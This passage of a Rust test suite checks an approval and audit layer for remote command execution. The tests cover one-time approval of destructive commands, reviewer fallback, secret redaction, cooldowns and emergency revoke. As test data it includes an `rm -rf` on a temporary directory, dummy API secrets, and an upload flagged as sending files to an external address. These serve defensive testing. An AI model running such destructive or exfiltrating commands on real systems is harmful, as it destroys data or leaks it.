        let (status, denied) = f.call("POST", &path, upload.clone()).await;
        assert_eq!(
            (status, denied["error"].as_str()),
            (StatusCode::FORBIDDEN, Some("approval_required")),
            "{denied}"
        );
        let request = f.store.view().unwrap().pending.remove(0);
        let review = request.review.clone().unwrap();
        assert_eq!(
            (
                review.verdict,
                review.reason.as_str(),
                review.source.as_str()
            ),
            (Verdict::Ask, "会把文件发到外部地址", "http")
        );
        f.approve(denied["request_id"].as_str().unwrap(), "7d")
            .await;
        assert_eq!(
            f.store.view().unwrap().approvals[0].scope,
            crate::access::ApprovalScope::Session,
            "a flagged operation is approved once"
        );
        let (status, job) = f.call("POST", &path, upload.clone()).await;
        assert_eq!(status, StatusCode::OK, "{job}");
        wait(job).await;
        {
            let seen = seen.lock().unwrap();
            let text = serde_json::to_string(&*seen).unwrap();
            assert!(
                !text.contains("sk-live"),
                "secrets never reach the reviewer"
            );
            assert_eq!(seen[0]["detail"]["env_keys"], json!(["API_KEY"]));
            assert_eq!(seen[0]["context"]["mode"], "allow");
        }
        // Reviewer down: high-risk operations go to a person, marked as a fallback.
        f.store
            .set_review(
                ReviewSettings {
                    backend: ReviewBackend::Http,
                    url: Some("http://127.0.0.1:9/decide".into()),
                    timeout_ms: Some(500),
                    ..Default::default()
                },
                None,
            )
            .unwrap();
        let (status, down) = f
            .call(
                "POST",
                &path,
                json!({"program":"/bin/sh","args":["-c","echo offline > out.txt"]}),
            )
            .await;
        assert_eq!(
            (status, down["error"].as_str()),
            (StatusCode::FORBIDDEN, Some("approval_required"))
        );
        let pending = f.store.view().unwrap().pending;
        let fallback = pending
            .iter()
            .find(|r| r.id == down["request_id"].as_str().unwrap())
            .and_then(|r| r.review.clone())
            .unwrap();
        assert!(fallback.fallback && fallback.verdict == Verdict::Ask);
        let log = f.store.audit(200, None, Some(&f.caller), None).unwrap();
        assert!(log.verified);
        assert!(log.entries.iter().any(|e| {
            e.event == EventKind::Operation
                && e.review
                    .as_ref()
                    .is_some_and(|r| r.verdict == Verdict::Allow && r.reason == "常规构建")
        }));
    }
    #[cfg(unix)]
    #[tokio::test]
    async fn operations_are_audited_redacted_and_destructive_commands_need_a_one_time_approval() {
        use crate::access::{EventKind, Risk};
        let f = Fixture::new().await;
        f.store
            .change(&f.caller, [(Capability::Exec, Mode::Allow)].into())
            .unwrap();
        let path = format!("/api/v1/mesh/nodes/{}/exec", f.running.app.node);
        let wait = |job: Value| {
            let f = &f;
            async move {
                let job_path = format!("/api/v1/mesh/jobs/{}", job["id"].as_str().unwrap());
                tokio::time::timeout(Duration::from_secs(5), async {
                    loop {
                        let (_, job) = f.call("GET", &job_path, Value::Null).await;
                        if job["outcome"] != "running" {
                            break;
                        }
                        tokio::time::sleep(Duration::from_millis(10)).await;
                    }
                    while !f.store.view().unwrap().sessions.is_empty() {
                        tokio::task::yield_now().await;
                    }
                })
                .await
                .unwrap();
            }
        };
        // An ordinary command in Allow mode runs and is logged without its secret.
        let (status, job) = f
            .call(
                "POST",
                &path,
                json!({"program":"/bin/echo","args":["deploy","--token","hunter2-secret"],"env":{"API_KEY":"sk-live-0123456789abcdef"}}),
            )
            .await;
        assert_eq!(status, StatusCode::OK, "{job}");
        wait(job).await;
        let log = f.store.audit(200, None, Some(&f.caller), None).unwrap();
        assert!(log.verified);
        let run = log
            .entries
            .iter()
            .find(|e| e.operation.as_ref().is_some_and(|o| o.kind == "exec.run"))
            .expect("operation recorded");
        let operation = run.operation.as_ref().unwrap();
        // `echo` is on the read-only list: logged, but never reviewed or rate counted.
        assert_eq!(
            (operation.kind.as_str(), operation.risk),
            ("exec.run", Risk::Read)
        );
        let detail = run.detail.as_ref().expect("operation detail");
        assert_eq!(detail.argv, ["/bin/echo", "deploy", "--token", "***"]);
        assert_eq!(detail.env_keys, ["API_KEY"]);
        let job_id = detail.job.clone().expect("job id");
        let finished = log
            .entries
            .iter()
            .find(|e| {
                e.operation
                    .as_ref()
                    .is_some_and(|o| o.kind == "exec.finished")
            })
            .expect("finish recorded");
        let end = finished.detail.as_ref().unwrap();
        assert_eq!(end.job.as_deref(), Some(job_id.as_str()));
        assert_eq!(
            (
                end.outcome.as_deref(),
                end.exit_code,
                finished.result.as_str()
            ),
            (Some("exited"), Some(0), "ok")
        );
        assert!(end.duration_ms.is_some() && end.stdout_bytes.unwrap_or(0) > 0);
        assert_eq!(
            end.argv, detail.argv,
            "the finish keeps the redacted command"
        );
        assert!(
            end.stdout_tail
                .as_deref()
                .is_some_and(|t| t.contains("deploy")),
            "{end:?}"
        );
        assert!(
            !log.entries.iter().any(|e| e
                .operation
                .as_ref()
                .is_some_and(|o| o.kind == "exec.status")),
            "job polls fold into the finish entry"
        );
        assert_eq!(
            (run.status, run.transport.as_deref(), run.result.as_str()),
            (Some(200), Some("e2e"), "ok")
        );
        assert_eq!(run.basis.as_deref(), Some("allow"));
        assert!(
            operation.summary.contains("--token ***"),
            "{}",
            operation.summary
        );
        assert!(operation.summary.contains("(env API_KEY)"));
        let text =
            std::fs::read_to_string(f._root.path().join("target/access-audit.jsonl")).unwrap();
        assert!(
            !text.contains("hunter2") && !text.contains("sk-live"),
            "secret in the audit file"
        );

        // A destructive command asks even though Exec is Allow, and says what it will do.
        let victim = f._root.path().join("victim");
        std::fs::create_dir_all(victim.join("inner")).unwrap();
        let destroy = json!({"program":"/bin/rm","args":["-rf", victim.to_str().unwrap()]});
        let (status, denied) = f.call("POST", &path, destroy.clone()).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert_eq!(denied["error"], "approval_required");
        let id = denied["request_id"].as_str().unwrap().to_owned();
        let request = f.store.view().unwrap().pending.remove(0);
        let asked = request.operation.unwrap();
        assert!(
            asked.confirm && asked.summary.contains("rm -rf"),
            "{asked:?}"
        );
        // Revoking the approval before use makes the next call ask again.
        f.approve(&id, "8h").await;
        let approval = f.store.view().unwrap().approvals.remove(0);
        assert_eq!(
            approval.scope,
            crate::access::ApprovalScope::Session,
            "8h is narrowed to once"
        );
        f.store.revoke(Some(&id), false).unwrap();
        let (status, again) = f.call("POST", &path, destroy.clone()).await;
        assert_eq!(
            (status, again["error"].as_str()),
            (StatusCode::FORBIDDEN, Some("approval_required"))
        );
        assert!(victim.exists());
        // Approved once: runs once.
        f.approve(again["request_id"].as_str().unwrap(), "session")
            .await;
        let (status, job) = f.call("POST", &path, destroy.clone()).await;
        assert_eq!(status, StatusCode::OK, "{job}");
        wait(job).await;
        assert!(!victim.exists());
        let (status, third) = f.call("POST", &path, destroy.clone()).await;
        assert_eq!(
            (status, third["error"].as_str()),
            (StatusCode::FORBIDDEN, Some("approval_required"))
        );
        // Denied: the requester waits out the cooldown.
        crate::access::api::route(
            &f.running.app.path,
            "POST",
            &format!("/access/requests/{}", third["request_id"].as_str().unwrap()),
            "",
            json!({"decision":"deny"}),
            None,
        )
        .await
        .unwrap();
        let (status, cooldown) = f.call("POST", &path, destroy).await;
        assert_eq!(
            (status, cooldown["error"].as_str()),
            (StatusCode::FORBIDDEN, Some("approval_cooldown"))
        );

        let log = f.store.audit(200, None, Some(&f.caller), None).unwrap();
        assert!(log.verified);
        let kinds: Vec<_> = log.entries.iter().rev().map(|e| e.event).collect();
        for kind in [
            EventKind::RequestCreated,
            EventKind::Approved,
            EventKind::Denied,
            EventKind::Operation,
        ] {
            assert!(kinds.contains(&kind), "{kind:?} missing from {kinds:?}");
        }
        let created = log
            .entries
            .iter()
            .find(|e| e.event == EventKind::RequestCreated)
            .unwrap();
        assert!(
            created
                .operation
                .as_ref()
                .unwrap()
                .summary
                .contains("rm -rf")
        );
        let destroyed = log
            .entries
            .iter()
            .filter(|e| e.event == EventKind::Operation)
            .filter(|e| e.operation.as_ref().is_some_and(|o| o.confirm))
            .collect::<Vec<_>>();
        assert!(
            destroyed
                .iter()
                .any(|e| e.status == Some(200) && e.basis.as_deref() != Some("allow"))
        );
        assert!(destroyed.iter().any(|e| e.result == "refused"));
        f.running.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn session_approval_polling_cooldown_and_emergency_revoke() {
        let f = Fixture::new().await;
        f.store
            .change(&f.caller, [(Capability::Terminals, Mode::Ask)].into())
            .unwrap();
        let (_, first) = f.call("GET", &f.terminal("one"), Value::Null).await;
        assert_eq!(first["error"], "approval_required");
        let id = first["request_id"].as_str().unwrap();
        let (_, pending) = f
            .call(
                "GET",
                &format!("/api/v1/mesh/access/requests/{id}"),
                Value::Null,
            )
            .await;
        assert_eq!(pending["state"], "pending");
        assert!(f.store.request(id, "another-requester").unwrap().is_none());
        let third_path = f._root.path().join("third/peers.json");
        std::fs::create_dir_all(third_path.parent().unwrap()).unwrap();
        Config::update(&third_path, |_| Ok(())).unwrap();
        let third = Config::identity(&third_path).unwrap().public().clone();
        Config::update(&f.running.app.path, |c| {
            let mut grant = Grant::issue(
                "third-fixture",
                Permissions {
                    messages: true,
                    ..Default::default()
                },
            );
            let mut pinned = Pinned::new(third.clone());
            pinned.verified = true;
            grant.peer = Some(pinned);
            c.grants.insert(third.node_id.clone(), grant);
            Ok(())
        })
        .unwrap();
        let mut request = axum::http::Request::get(format!("/api/v1/mesh/access/requests/{id}"))
            .header("x-cranibox-target", &f.running.app.node)
            .body(Body::empty())
            .unwrap();
        request.extensions_mut().insert(Authenticated {
            node_id: third.node_id,
            endpoint_id: Some(
                agent_workspace_runtime::peers::identity::unhex(&third.signing_key).unwrap(),
            ),
            transport: TransportKind::Iroh,
            e2e: true,
        });
        assert_eq!(
            f.running
                .mesh_router()
                .oneshot(request)
                .await
                .unwrap()
                .status(),
            StatusCode::NOT_FOUND
        );
        f.approve(id, "session").await;
        let session = f
            .store
            .start(&f.caller, Capability::Terminals, "one")
            .unwrap();
        assert!(session.valid());
        let (_, second) = f.call("GET", &f.terminal("two"), Value::Null).await;
        assert_eq!(second["error"], "approval_required");
        assert_ne!(first["request_id"], second["request_id"]);
        let second_id = second["request_id"].as_str().unwrap();
        crate::access::api::route(
            &f.running.app.path,
            "POST",
            &format!("/access/requests/{second_id}"),
            "",
            json!({"decision":"deny"}),
            None,
        )
        .await
        .unwrap();
        let (_, denied) = f.call("GET", &f.terminal("two"), Value::Null).await;
        assert_eq!(denied["error"], "approval_cooldown");
        computer::owner(
            &f.running.app,
            agent_workspace_runtime::peers::computer::OwnerCommand::EmergencyStop {},
        )
        .await
        .unwrap();
        assert!(!session.valid());
        assert!(f.store.view().unwrap().approvals.is_empty());
        assert!(
            f.store
                .audit(100, None, None, None)
                .unwrap()
                .entries
                .iter()
                .any(|e| e.event == crate::access::EventKind::EmergencyDisconnect)
        );
        f.running.shutdown().await.unwrap();
    }

    #[tokio::test]
    async fn timed_approval_allows_second_session_and_mesh_cannot_approve() {
        let f = Fixture::new().await;
        f.store
            .change(&f.caller, [(Capability::Terminals, Mode::Ask)].into())
            .unwrap();
        let (_, body) = f.call("GET", &f.terminal("one"), Value::Null).await;
        let id = body["request_id"].as_str().unwrap();
        for (method, path, body) in [
            ("GET", "/api/v1/app/access".into(), Value::Null),
            (
                "PUT",
                format!("/api/v1/app/access/{}", f.caller),
                json!({"terminals":"allow"}),
            ),
            (
                "POST",
                format!("/api/v1/app/access/requests/{id}"),
                json!({"decision":"approve","scope":"8h"}),
            ),
        ] {
            assert_eq!(f.call(method, &path, body).await.0, StatusCode::FORBIDDEN);
        }
        f.approve(id, "30m").await;
        let first = f
            .store
            .start(&f.caller, Capability::Terminals, "one")
            .unwrap();
        let second = f
            .store
            .start(&f.caller, Capability::Terminals, "two")
            .unwrap();
        assert!(first.valid() && second.valid());
        let (_, approved) = f
            .call(
                "GET",
                &format!("/api/v1/mesh/access/requests/{id}"),
                Value::Null,
            )
            .await;
        assert_eq!(approved["state"], "approved");
        f.running.shutdown().await.unwrap();
    }
}
